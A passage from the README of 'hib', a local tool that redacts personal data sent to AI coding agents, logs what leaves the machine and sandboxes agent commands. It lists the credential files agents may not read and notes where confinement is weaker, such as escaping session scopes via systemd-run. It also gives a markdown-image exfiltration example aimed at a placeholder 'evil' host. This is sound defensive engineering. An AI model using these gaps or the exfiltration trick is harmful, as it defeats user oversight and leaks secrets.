- **File names, URLs and slugs** (`_3077649_-_ivana_babic_learner_-_contact_form.pdf`, `/people/ivana-babic-cv`, `Ivana%20Babi%C4%87.pdf`) are read too, anywhere in the input, from a copy with separators turned into spaces, escapes decoded and words title-cased; what's found replaces the exact span.
- **A full name found once is found in every form** in the rest of that input, code included: `ivana babic`, `ivana_babic`, `ivana-babic`, `ivana.babic`, `IvanaBabic`, any case, with diacritics folded (`Babić` = `babic`). All forms get the same placeholder (it restores to the form found first). Only names of two or more parts, each at least 3 letters: a single word never spreads.
- **Failure is path-specific:** router requests and sensitive-workspace prompts wait for approval if name detection is enabled but unavailable or errors; approval can send text without those name findings. The classifier skips its model call on a name-detection error. Read copies, captured command output and proxied MCP results continue with their other guards and report that names were not checked; they do not wait for a separate name-detection approval.
- **Any size, within a budget:** long input is scanned line by line in pieces the model can read, within `nerBudgetSec` (120 s by default) and a memory limit. Unscanned free-text cells and lines meeting the fallback rules (4+ words) become one `[…-TEXT-n]` token each, and router requests and sensitive-workspace prompts wait for your approval with a reason saying how far detection got. Read copies, captured output and proxied MCP results report the limitation without that additional approval.
- **Encoded payloads:** a base64, hex or percent-encoded blob is decoded and scanned too (its string literals as well, since code lines are skipped); a name inside hides the whole blob.
- **Measured** on two small hand-labelled sets in English, Croatian, Serbian and German: 24/24 and 19/20 entities found, 0 and 2 code false positives, about 20 ms per typical prompt, about 600 MB of memory once loaded. It's a model, so it will miss things; it adds to the rules and doesn't replace them.

## What left the machine

- `hib workspace egress` shows what an agent session sent: each turn's redacted prompt, the account it went to, and every tool call.
- `hib egress [--here]` lists every router call (from `hib ask`, `hib chat`, `hib analyze`, the browser chat and the API): the time, model, size and what the guard found. The advisor's and classifier's calls are listed too.
- `hib egress last` or `hib egress <id>` prints the exact text that was sent.

The log stores the redacted text locally in `~/.hib/hib.db`, so anything the guard missed is in there too.

## Security event log

The daemon writes security events as JSON lines to `~/.hib/events/events.jsonl`, for a log collector to ship and alert on (the contract SIB implements is schema 1 in its `docs/hib-events-spec.md`).
- **Events:** daemon start and stop, a `daemon.alive` heartbeat every 5 minutes (so a crash or kill shows as heartbeats that stop with no `daemon.stop`), refused requests (bad token, Host or Origin), guard decisions, approvals waiting, tool permissions (allowed, always, denied; by you, a rule or auto mode), sandboxed commands reaching a new host, raw data reads blocked in sensitive folders, a refused hash key, reverted changes to git hooks or tool config (critical), changes to shell startup files and user-level agent config during a turn (`home.changed`), browser terminals opened, agent sessions starting and ending, and a missing OS sandbox.
- **Never in it:** prompts, model or tool output, file contents, diffs, the token or vault values. Commands, URLs and guard reasons go through the guard (identifiers and secrets become `[CATEGORY]`) and are cut to 300 characters; paths are relative to the workspace. Every other field built from user or agent text (tool names, hosts, paths, reasons) is checked for secrets too.
  - The log also hides what the guard has no pattern for: `user:pass@` in URLs, `curl -u user:pass`, `Authorization`, `Cookie` and `X-…-Key` header values, percent-encoded runs, and opaque runs (letters and digits mixed, 16+ characters; 8+ next to a line break, for a key split across lines). Zero-width characters are removed and look-alike forms folded first. So a full git commit hash or an id like `x86_64-linux-gnu` shows as `[OPAQUE]`.
  - `test/events-fuzz.test.ts` tries to get secrets through every field: known and near-miss key formats in headers, URLs, env assignments, flags, JSON, base64, hex and URL encoding, zero-width characters, homoglyphs, line splits, the 300-character cut, huge input and lone surrogates.
- Refused requests are logged once per reason and peer per minute, with a count.
- The folder holds event files only, so a collector can mount it alone; hib refuses an `[events] dir` that is, or contains, `~/.hib`. Folder 0700, files 0600.

```toml
[events]
enabled = true          # default
dir = "~/.hib/events"   # default
max_mb = 20             # rotate at this size: events.jsonl.1 … .keep
keep = 5
heartbeat_sec = 300     # daemon.alive interval; 0 = off
profile = "local"       # each field whole; "siem" coarsens the five below
workspace = "path"      # or "name" (last folder), "hash" (keyed hash of the path)
account = "name"        # or "hash": claude@<keyed hash>
net_host = "full"       # or "domain": registrable domain; url cut to scheme://domain too
command = "full"        # or "program": a best-effort program label, not the redacted line
remote = true           # false: auth.failure carries no peer address
session_scope = false   # Linux: each agent CLI in a systemd user scope named after its session
```

- **Two profiles.** `local` (the default) logs every field whole: the most use for an investigation, for a collector on this machine, under the same access rules as the rest of `~/.hib`. `siem` is for logs that leave the machine (a central SIEM, another team's store): coarsen before the data crosses that boundary, and keep the detail here. A setting given on its own overrides the profile.

  | | `local` | `siem` |
  |---|---|---|
  | `workspace` | path | hash |
  | `account` | name | hash |
  | `net_host` | full | domain |
  | `command` | full | program |
  | `remote` | included | left out |

- **Hashes** are HMAC-SHA256 with a key made on first use in `~/.hib/events.key`, never in the events folder: the same folder or account gives the same hash on one machine, so events still correlate, but a guessed path can't be checked without the key. hib refuses a key that is a symlink, not a regular file, not yours, readable by group or others, larger than 65 bytes, or not exactly 64 lowercase hex characters (an optional newline after); it then drops the event rather than write the field whole, and writes one `events.key_refused` warning per run with only a `reason` (`symlink`, `not_regular`, `not_owner`, `mode`, `format`, `unreadable`). The key is checked at daemon start, so a bad key shows before the first session; heartbeats keep going either way.
- **Domains** are the registrable domain under an ICANN suffix of the Public Suffix List (`tldts`). Private suffixes are left out, so a tenant name doesn't leave the machine: `acme-payroll.s3.amazonaws.com` becomes `amazonaws.com`, `you.github.io` becomes `github.io`. Hosts are read the way `new URL` reads them (`https://evil.com\@good.com/` is `evil.com`; IDN comes out as punycode; `127.1` and `::ffff:10.0.0.1` are the addresses they spell). Loopback becomes `localhost`; IP addresses `[IP-INTERNAL]` (private, link-local such as `169.254.169.254`, CGNAT, ULA, unspecified) or `[IP-EXTERNAL]`; a name under no ICANN suffix (`.corp`, `.local`, `.internal`, `.arpa`, a single label) `[INTERNAL]`; a placeholder the scrubber already put there keeps only its category (`[IP-INTERNAL]`), other bracketed text is `[INTERNAL]`; anything that doesn't parse `[HOST]` or `[URL]`.
- **`command = "program"` is lossy.** It skips assignments and wrappers (`sudo -u root`, `env -i`, `nice`, `timeout`) and looks inside `sh -c '…'`, and honours quotes, but expands nothing: `a | b` is labelled `a`, and aliases or scripts aren't followed. When it can't tell safely (an unbalanced quote, a `$(…)` or backtick before the program), the label is `[COMMAND]`. It also drops the arguments most detections match on. Treat it as a label; process telemetry (Falco, auditd) is the source of truth for what ran.
- **Tracing processes to a session:** hib starts each agent CLI with `HIB_SESSION=<session_id>`, the same id as the events' `session_id`. Every process the agent starts inherits it, including `npm` installs and detached ones, so process telemetry (Falco's `proc.env`) can tie them to the session. It's passed as the first variable, but launchers (mise's wrappers) and bash reorder the environment, and Falco reads only its first 4 KB; a process started with a cleared environment (`env -i`) loses it. Treat it as best effort.
- **Session scopes (Linux, `session_scope = true`):** each Claude or Codex CLI starts in a systemd user scope of its own, `hib-<session_id>-<8 hex>.scope` (a new one each time the CLI starts), named on `session.start` as `scope`. Everything the agent starts stays in that cgroup, whatever it does to its environment, so Falco can match the session on the process's cgroup instead. Checked live with Claude Code and Codex: the shell, `sh -c` children, background jobs and `env -i setsid` all stayed in the scope, and a command couldn't start a new scope of its own from inside the agent's OS sandbox (the user bus isn't reachable). Without that sandbox a command could, through `systemd-run --user`, though the `systemd-run` call itself still shows in the session's scope. Scopes aren't stopped when a session ends, so what a command left running keeps running, as before. If systemd can't be reached, `daemon.start` says `session_scope: "unavailable"`, hib writes a `scope.unavailable` warning and runs sessions unscoped. Router requests and browser terminals have no session and aren't scoped.
- The settings cover the fields they name, not text elsewhere in an event: a command that `cd`s into the workspace still shows that path unless `command = "program"`. With `command = "program"`, `data.block` also gives only its fixed reason, without the file name or script path that set it off.

## Performance

Synthetic 10,000-row files with planted values, generated and measured by `bun test/manual/bench.ts 10000 --ner` (rerun it to check your machine). Measured on an Apple M3 Pro (11 cores, 36 GB), macOS 27, Bun 1.4.3.

| Stage | customers.csv (1.3 MB) | siem.jsonl (5.5 MB, ECS-style) |
|---|---:|---:|
| Load and parse | 48 ms | 28 ms |
| Pseudonymise by column | 93 ms | 154 ms |
| Pseudonymise plus the regex guard on each text cell (what a sensitive folder's Read gets) | 280 ms | 567 ms |
| Profile (all `hib analyze` sends) | 10 ms | 14 ms |
| Name model load (once) | 260 ms, +470 MB | — |
| Name detection | ≈ 23 ms a row, on ~4–5 cores | ≈ 80 ms a row (500-row sample; a file name and URL in every row) |

- Without name detection both files are guarded in under half a second each, and the whole benchmark peaks at about 200 MB. With it the process peaks around 650–850 MB, and 10k rows would take about 4 minutes.
- `hib ask -f` refuses tables over 400,000 characters (about 1,900 rows of the CSV above). Name detection scans all of it within its time budget; past the budget, free-text cells are tokenised whole and the guard asks before sending. Bigger files go through `hib analyze`, which sends only the schema.
- **customers.csv:** every planted name, email, phone number and IP is hidden, including names repeated in the free-text `notes` column.
- **siem.jsonl:** usernames, hostnames, domains, internal and public IPs, emails, Windows SIDs, URL tokens and passwords on command lines are hidden, including inside `message` and `process.command_line`. So are base64-encoded `python3 -c` scripts that mention a third party's address (row "encoded payload"; the regex guard alone finds the address, name detection also finds names). A person's name that appears only in `message` (in no identifying field), or only in the slug form of a stored file name (`file.name`: `_3077649_-_ivana_babic_learner_-_….pdf`), stays readable without name detection: rows "name only in message" 3/3 and "name in slug" 3/3 readable. With name detection on a 500-row sample both are hidden, 0/3 and 0/3 readable (`bun test/manual/bench.ts 1000 --ner`, about 80 ms a row on this file, which has a file name and URL in every row).
- The pseudonymise and regex-guard rows above were rerun on 2026-10-20 after encoded payloads were added to the guard and to `siem.jsonl` (`bun test/manual/bench.ts 10000`, no name detection); the name-detection rows are from the earlier run. `siem.jsonl` has since gained a `file.name` column (now 6.3 MB); on 2026-10-20 its regex-guard stage took 690 ms.

## Security model

- **Network:** the daemon listens on `127.0.0.1` only.
  - Host header checks stop DNS rebinding.
  - Origin checks stop other websites, and there's no cookie for a cross-site request to carry.
  - API clients use the token in `~/.hib/token`.
  - The browser never gets the token. The link `hib serve` or `/web` prints carries a one-time login code, valid for 15 minutes; minting one needs the token. The browser trades it for its own session id, stored hashed on the daemon. It ends after 12 idle hours, and after 7 days at most. **Sign out** on the home page ends one browser; `hib logout` ends them all. The browser terminal opens with a one-time ticket (30 seconds, one folder), so no lasting credential ends up in a URL. The page keeps that id in `localStorage`, which browsers keep separate per port. A cookie on 127.0.0.1 would also go to every other local server, including one an agent wrote.
  - The page's Content-Security-Policy lets nothing load from elsewhere, and images in model output are never loaded. Restored text holds real values, so `![](https://evil/?d=…)` would otherwise send them out with no click.
- **Files:** everything in `~/.hib` is `0600`.
  - `hib.db` holds conversations as originals, plus the audit log, which records counts, never values.
  - `vault.key` seals each conversation's token map with AES-256-GCM.
- **Agent mode:** the CLI reads files itself; hib does not generally redact those reads or tool outputs. Workspace prompts and hib-added context get the minimal guard, with extra paths for sensitive Claude workspaces and proxied trusted MCP results as detailed in [Redaction scope](#redaction-scope). Router routes configured for agent mode likewise guard message contents, not the CLI's own file/tool traffic. Separate controls for workspace sessions include:
  - the folder boundary;
  - a one-time pre-scan for `.env` and key files;
  - per-action permission prompts.
- **Agent commands run in an OS sandbox.** It's the CLIs' own: Claude Code's Bash sandbox (Seatbelt on macOS, bubblewrap on Linux) and Codex's sandbox with a hib permission profile. It is on in every session, manual or auto, and it covers every process a command starts, including scripts the agent wrote. Inside it:
  - writes stay in the folder (and temp dirs);
  - the network is closed, so a command reaching a host asks first (Claude), or can't (Codex);
  - the daemon on localhost can't be reached;
  - these can't be read: `~/.hib` (the daemon token, database and vault key), every account's CLI login (`~/.claude*`, Codex's `auth.json`), `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.config/gh`, `~/.netrc` and `~/.git-credentials`.

  hib's permission prompts still decide what runs. The sandbox limits what an approved command can do.
- **What the sandbox doesn't cover:**
  - The CLIs' own file tools (Read, Edit) aren't sandboxed. They are held to the folder by permission rules and hib's prompts instead, and Claude's Read is denied the same credential paths as commands, plus `~/.npmrc` and whole CLI homes. A path can change between hib's check and the CLI's write (a directory swapped for a symlink). So git hooks and config, `.claude/`, `.codex/` and `.mcp.json` are also checked by content after every turn. Changes you didn't approve are put back, and the timeline says so. That's detection after the fact, not prevention: a file changed and used within the same turn has already been used. The deny rules and the sandbox's write limits are what prevent it.
  - Outside the folder, files that run code or steer an agent are watched the same way, but only reported: shell startup files (`~/.bashrc`, `~/.zshrc`, `~/.profile` and the rest, fish config), Claude's settings, `CLAUDE.md`, hooks, agents, commands and skills and Codex's `config.toml`, `AGENTS.md` and hooks (in `~/.claude` and `~/.codex` and in every account's `CLAUDE_CONFIG_DIR` / `CODEX_HOME`), `~/.gitconfig`, `~/.ssh/config`, `authorized_keys` and `rc`, autostart entries, systemd user units and `environment.d`. A change during a turn shows in the timeline and as a `home.changed` event (critical, or warning when every change was an edit you approved or touched only preferences). A preferences-only change is one to Claude's `settings.json` / `settings.local.json` or Codex's `config.toml` where only keys like `model`, `advisorModel`, `theme` or `model_reasoning_effort` changed, as `/model` or `/config` in another session does; it's marked `prefs_only`. A change to `hooks`, `permissions`, `env`, `statusLine`, MCP servers, `model_provider` or any other key stays critical. Symlinks are followed, so a stow-managed `~/.zshrc` edited through its link shows as `~/.zshrc (link target)`. Paths are shown under `~/` or `[CLI home]/`, never with your user name. A check that fails is reported, never silent. Nothing is put back, because you edit these files too and hib can't tell your edit in another terminal from the agent's (changing a setting in another Claude session, such as `/model`, rewrites `settings.json` and shows up too, as a preferences-only warning). This matters because the CLI's own file tools write through `/proc/self/fd/…`, so process telemetry like Falco can't see which file they wrote.
  - The macOS keychain stays reachable, so a command could ask for a login stored there. With the network closed, the only way out is back to the model's own vendor.
- **Tool config needs approval every time.** "Always allow edits" never covers `.claude/`, `.codex/`, `.git/` or `.mcp.json` inside the folder, so an agent can't quietly widen its own permissions or plant a git hook.
- **Policies can only be tightened over the API.** Lifting one takes `hib workspace normal` at the terminal, so the API token alone can't switch it off, and the API won't forget a sensitive folder either.
- **A policy covers the whole tree.** A sensitive folder's rules apply in every folder inside it, and a folder that contains a sensitive one is held to them too, since an agent there could read it. Opening hib on a folder that spans two sensitive folders pinned to different accounts is refused.
- **hib's own git calls run no repo code.** Background-task commits, merges and worktree setup run without hooks; a repo's hooks can be files the agent edited (husky, lefthook). No git call hib makes on its own (status, diffs, the advisor's diff) starts an fsmonitor, external diff or textconv from config. Commits you make from the web git panel still run your hooks.
- **Other local processes.** Anything else running as your user, outside an agent sandbox, can still read `~/.hib/token`. hib protects against its agents, not against your own account.
- **Plugins.** Trusting a plugin records a fingerprint of its files, and hib checks it before loading. That proves the files are the ones you reviewed. It doesn't isolate the code: trusted plugin code runs with hib's permissions. Agent commands can't read or write `~/.hib/plugins`, and the agent's edit tool would need your approval there. So swapping a file between the check and the load takes a process outside the sandbox.
- **Repo settings are ignored; your own still apply.** Claude sessions run in ask mode (`--permission-mode manual`, whatever `defaultMode` says) and load only your user settings, never the repo's `.claude/` settings or hooks: a cloned repo can't add allow rules, or hooks that run outside the sandbox. Your own `settings.json` allow rules, MCP servers and `CLAUDE.md` / `AGENTS.md` still load; broad allow rules there bypass hib's prompts, and commands in your own `sandbox.excludedCommands` run outside the sandbox. "Always" for an MCP or unknown tool covers only that exact call; a trusted read-only server's tools need no prompt.
- **Trusted MCP servers.** Only servers declared in `config.toml` with `read_only = true`, only their `readOnlyHint` tools, called by the daemon with a token the agent never sees, results guarded with the session vault (see Trusted read-only MCP servers). The CLI's own copy of a server with the same name is denied in hib sessions. The trust step is the config file, and a `command` entry there is a program the daemon runs: agents can't read `~/.hib`, commands can't write it (it's denied to them even when the workspace contains it, your home folder for one), and an edit there by the CLI's own file tools always asks (outside the folder, or a protected `.hib` inside it).
- **Rendering:** model output is rendered as markdown without raw HTML.

## Accounts

Each `CLAUDE_CONFIG_DIR` or `CODEX_HOME` is a separate login and quota. You address one as `claude@work/sonnet`. Each CLI gets a minimal environment plus its account's variables, so accounts never leak into each other.

Quota numbers come from the CLIs themselves: Claude's `rate_limit_event` and Codex's `rate_limits`.

Router sessions are one-shot and deleted from Codex history afterwards. Workspace sessions are kept so they can be resumed:
- Claude's appear under `claude --resume` for that folder.
- Codex's are stored in `~/.codex/sessions`.

## Config: `~/.hib/config.toml`

The file is created on first run. It holds:
- routes and their candidates
- accounts
- advisor models
- model tiers
- guard terms, `askOn` and `agentDirs`
- `[events]`: the security event log
- `[mcp.<name>]`: trusted read-only MCP servers (see Trusted read-only MCP servers)

## Plugins

```sh
hib plugin install git://host/repo.git | https://…/x.md | ./path
hib plugin list | trust <name> | update <name> | remove <name>
```

Markdown files with `kind:` in their frontmatter add capabilities:

| kind | what it adds |
|---|---|
| `skill` | a `/name args` command; the body is a template with `{{args}}` |
| `agent` | a persona, used as the model `hib/agent/<name>` |
| `route` | a new task class with its candidates, keywords and level |
| `guard` | extra terms, regex patterns and `askOn` entries; these can only tighten the guard |
| `advisor` | a review checklist for the given classes |

Code plugins are `*.provider.ts` files that default-export a `Provider`. They load only after `hib plugin trust`. Trust is tied to the pinned commit, so an update that changes code drops trust and shows you the diff. See `examples/plugins/starter`.

## Development

```sh
bun test            # unit + end-to-end tests with fake providers; no CLI login needed
bunx tsc --noEmit   # typecheck
```

The tests cover:
- the guard: cases derived from sib, false positives on code, round trips, streaming restore and sealing
- the CLI stream parsers, against captured fixtures
- the router engine end to end: what reaches the wire, failover, advisor, resume, learning and arena
- workspace sessions: permission scoping, restoring tokens in tool input, live fan-out and the busy lock
- background tasks against a real git repo: worktree, auto mode, notifications, merge, discard and restart
- the file jail, the git panel, and plugin trust

CI runs the typecheck and tests on Ubuntu and macOS.

### Acceptance tests: the scripted agent

For tests that run a real daemon end to end (for example hib's events through a SIEM to its alerts), hib can drive a workspace session with a scripted agent instead of Claude Code or Codex. It is off unless the config names a script folder:

```toml
[testing]
script_dir = "~/hib-e2e/scripts"   # turns on the model script/replay; never set this on a machine you use
```

With it set, `daemon.start` carries `script_driver: true` and the daemon prints a TEST MODE warning. A `[providers.script]` entry alone does nothing, and the script model is never used for routing or as an advisor. Run the test daemon with `HOME` set to a throwaway folder, since scripts can write under `~/`.

A message containing `hib-script:<name>` replays `<script_dir>/<name>.json`, which is an array of steps:

| Step | What happens |
|---|---|
| `{"say": "text"}` | assistant text |
| `{"edit": "path", "content": "..."}` | a Write, asked like Claude's, and written if allowed |
| `{"command": "cat data.csv"}` | a Bash call, asked, never run |
| `{"network": "host"}` | a sandboxed command reaching a new host, asked |
| `{"fetch": "https://..."}` | a WebFetch, asked, nothing fetched |
| `{"write": "path", "content": "..."}` | a write hib isn't asked about, as through a swapped symlink (causes `protected.reverted` or `home.changed`) |

Paths are workspace-relative or `~/...`; absolute paths and `..` are refused. Each step goes through hib's real permission, data-rule, protected-file and home-watch code, so the events are the ones a CLI session would write. No agent CLI process runs, so process telemetry (Falco) sees none of it.

Driving it headless over the API, with the token from `~/.hib/token` as `Authorization: Bearer`:
1. `POST /hib/workspaces {"root": "/path"}` registers the folder.
2. `POST /ws/turn?root=/path {"model": "script/replay", "text": "hib-script:e2e"}` starts a turn and returns its `sessionId`.
3. Follow `GET /ws/sessions/<id>/stream?root=/path` (server-sent events) and answer each `permission` with `POST /ws/permission?root=/path {"sessionId", "id", "choice": "allow" | "deny"}`.

`auth.failure` needs no script: send any `/hib/...` request with a wrong token.

Layout: `src/` is the daemon, router, guard, providers and the workspace drivers and sessions; `src/tui/` is the terminal UIs; `web/` is the browser UI; `test/` is the tests.

## License

[MIT](LICENSE)
